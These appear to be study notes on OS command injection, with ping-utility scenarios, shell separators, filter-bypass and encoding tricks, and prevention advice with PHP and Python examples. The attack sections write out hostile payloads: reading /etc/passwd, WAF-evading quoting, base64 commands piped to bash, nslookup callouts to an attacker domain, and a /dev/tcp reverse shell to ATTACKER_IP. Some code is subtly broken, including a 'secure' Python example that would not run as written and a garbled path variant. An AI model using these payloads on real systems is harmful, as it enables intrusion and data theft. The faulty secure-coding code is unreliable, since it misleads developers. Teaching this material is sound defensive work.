### Command Injection - Study Notes

#### **Core Concept**

Command Injection is a critical web security vulnerability that allows an attacker to execute arbitrary operating system commands on the server hosting a web application. This typically occurs when an application passes unsafe user-supplied data to a system shell.

#### **How Command Injection Works**

Applications sometimes need to interact with the underlying operating system and execute system commands. When user input is improperly sanitized and directly concatenated into these commands, attackers can break out of the intended command context and execute their own commands.

---

#### **Basic Attack Examples**

**Scenario 1: Website Ping Utility**  
An application has a feature that lets users ping other servers to check connectivity:

Normal usage: User enters `192.168.1.1`  
Server executes: `ping -c 3 192.168.1.1`

**Attack:** User enters `192.168.1.1; cat /etc/passwd`  
Server executes: `ping -c 3 192.168.1.1; cat /etc/passwd`  
_Result:_ The server pings the address AND displays the password file.

**Scenario 2: File Directory Listing**  
An application shows contents of a user-specified directory:

Normal usage: User enters `documents`  
Server executes: `ls -la documents`

**Attack:** User enters `documents; whoami`  
Server executes: `ls -la documents; whoami`  
_Result:_ Lists directory contents AND shows the current user account.

---

#### **Command Separators and Operators**

Different operating systems support various command separators:

**Unix/Linux Separators:**

- `;` - Execute multiple commands sequentially
    
- `&` - Run command in background
    
- `&&` - Execute next command only if previous succeeds
    
- `||` - Execute next command only if previous fails
    
- `|` - Pipe output between commands
    
- `` ` `` - Backticks for command substitution
    
- `$()` - Command substitution
    

**Windows Separators:**

- `&` - Command separator
    
- `&&` - Conditional execution
    
- `|` - Pipe
    
- `||` - Conditional execution
    

---

#### **Advanced Bypass Techniques**

**1. Bypassing Space Filters**

- **Scenario:** Application filters or blocks spaces
    
- **Bypass Methods:**
    
    - **Tab character:** `cat\t/etc/passwd`
        
    - **IFS (Internal Field Separator):** `cat${IFS}/etc/passwd`
        
    - **Brace expansion:** `{cat,/etc/passwd}`
        
    - **Variable substitution:** `cat$@/etc/passwd`
        

**2. Bypassing Blacklisted Commands**

- **Scenario:** Application blocks specific commands like `cat`, `ls`, `whoami`
    
- **Bypass Methods:**
    
    - **Command variations:** `c'a't`, `c"a"t`, `c\at`
        
    - **Path variations:** `/bin/cat`, `\b\i\n\c\a\t`
        
    - **Alternative commands:**
        
        - Instead of `cat`: `more`, `less`, `head`, `tail`, `nl`
            
        - Instead of `ls`: `dir`, `find`, `echo *`
            

**3. Using Encoding and Obfuscation**

- **URL Encoding:** `cat%20/etc/passwd`
    
- **Double URL Encoding:** `cat%2520/etc/passwd`
    
- **Hex Encoding:** `cat\x20/etc/passwd`
    
- **Base64 Encoding:**
    
    bash
    

echo "Y2F0IC9ldGMvcGFzc3dk" | base64 -d | bash

**4. Time-Based Detection**

- **Use delayed commands to confirm injection without visible output:**
    
    - Linux: `; sleep 5`
        
    - Windows: `& timeout 5`
        

**5. Out-of-Band Techniques**

- **Use external interactions to confirm execution:**
    
    - Linux: `; nslookup attacker-controlled-domain.com`
        
    - Windows: `& nslookup attacker-controlled-domain.com`
        

---

#### **Real-World Attack Scenarios**

**1. Web Application Firewall Bypass**

text

Original: ; cat /etc/passwd
Bypass: ; c'a't /e'tc'/pa'ss'wd

**2. Chained Commands for Privilege Escalation**

text

; whoami; id; ls -la /root

**3. File Upload and Execution**

text

; echo 'malicious code' > /tmp/exploit.sh; chmod +x /tmp/exploit.sh; /tmp/exploit.sh

**4. Reverse Shell Creation**

text

; bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1

---

#### **How to Prevent Command Injection**

**1. Avoid Calling OS Commands Directly**

- Use built-in language functions instead of shell commands
    
- Example: Use PHP's `file_get_contents()` instead of `cat`
    

**2. Input Validation and Whitelisting**

- Validate against a strict whitelist of permitted characters
    
- Reject any input containing shell metacharacters
    

**3. Proper Input Sanitization**

- Escape or encode special characters
    
- Use language-specific escaping functions:
    
    - PHP: `escapeshellarg()`, `escapeshellcmd()`
        
    - Python: `shlex.quote()`
        
    - Java: Use `ProcessBuilder` with command arrays
        

**4. Least Privilege Principle**

- Run application with minimal necessary permissions
    
- Use dedicated low-privilege service accounts
    

**5. Secure Coding Examples**

**Vulnerable PHP Code:**

php

<?php
$ip = $_GET['ip'];
system("ping -c 3 " . $ip);
?>

**Secure PHP Code:**

php

<?php
$ip = $_GET['ip'];
// Validate IP format
if (filter_var($ip, FILTER_VALIDATE_IP)) {
    $safe_ip = escapeshellarg($ip);
    system("ping -c 3 " . $safe_ip);
} else {
    echo "Invalid IP address";
}
?>

**Secure Python Code:**

python

import subprocess
import shlex

user_input = input("Enter IP: ")
if validate_ip(user_input):  # Custom validation function
    safe_input = shlex.quote(user_input)
    subprocess.run(f"ping -c 3 {safe_input}", shell=False)

**6. Additional Security Measures**

- Use web application firewalls (WAF)
    
- Implement proper logging and monitoring
    
- Regular security testing and code reviews